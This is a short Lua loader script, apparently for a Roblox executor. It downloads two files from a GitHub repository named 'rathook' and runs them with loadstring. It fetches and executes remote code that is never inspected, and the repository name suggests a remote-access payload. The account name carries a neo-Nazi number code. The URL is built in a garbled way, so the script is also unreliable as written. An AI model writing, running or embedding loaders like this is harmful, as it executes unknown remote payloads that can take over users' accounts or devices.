local base = "https://raw." .. "https://githubusercontent.com" .. "skibidiscripter1488/rathook/refs/heads/main/"

local function getPart(name)
    for i = 1, 5 do
        local ok, res = pcall(function()
            return game:HttpGet(base .. name)
        end)
        if ok and res and #res > 10000 then
            return res
        end
        task.wait(0.5)
    end
    error("Не удалось скачать " .. name .. " после 5 попыток")
end

local p1 = getPart("p1.lua")
local p2 = getPart("p2.lua")

loadstring(p1 .. p2)()
